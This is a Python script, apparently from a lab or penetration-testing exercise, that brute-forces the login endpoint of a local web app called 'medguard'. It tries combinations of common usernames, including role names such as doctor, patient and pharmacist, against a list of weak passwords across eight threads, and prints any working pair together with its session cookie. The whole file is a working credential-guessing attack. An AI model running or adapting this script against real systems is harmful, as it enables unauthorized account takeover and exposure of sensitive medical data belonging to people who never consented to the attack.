import requests, itertools
from concurrent.futures import ThreadPoolExecutor

url='http://127.0.0.1:5003/login'
users=['admin','administrator','user','user1','user2','test','testuser','john','jane','alice','bob','doctor','patient','patient1','medguard','guest','demo','sarah','mike','david','emma','chris','root','pharmacist','nurse']
pws=['password','Password1','password1','password123','Password123','123456','12345678','123456789','qwerty','letmein','welcome','admin','admin123','root','toor','test','test123','guest','changeme','secret','iloveyou','monkey','dragon','master','sunshine','princess','football','baseball','abc123','111111','000000','passw0rd','p@ssw0rd','P@ssw0rd123','medguard','MedGuard','medguard123','prescription','doctor','patient','health','1234','12345','1234567','654321','qwerty123','1q2w3e4r','zxcvbnm','asdfgh','Passw0rd!','Password!','Welcome1','Welcome123','Admin@123','Test@123','user123','test@123','sarah123','john123','alice123']
found=[]
def check(c):
    u,p=c
    try:
        r=requests.post(url, json={'username':u,'password':p}, timeout=5, allow_redirects=False)
    except Exception:
        return None
    if r.status_code==200:
        return (u,p,r.status_code,r.text[:300],r.headers.get('Set-Cookie'))
    return None
combos=list(itertools.product(users,pws))
print('combos',len(combos))
with ThreadPoolExecutor(max_workers=8) as ex:
    for res in ex.map(check, combos):
        if res:
            print('FOUND',res, flush=True)
            found.append(res)
            break
if not found:
    print('none found')
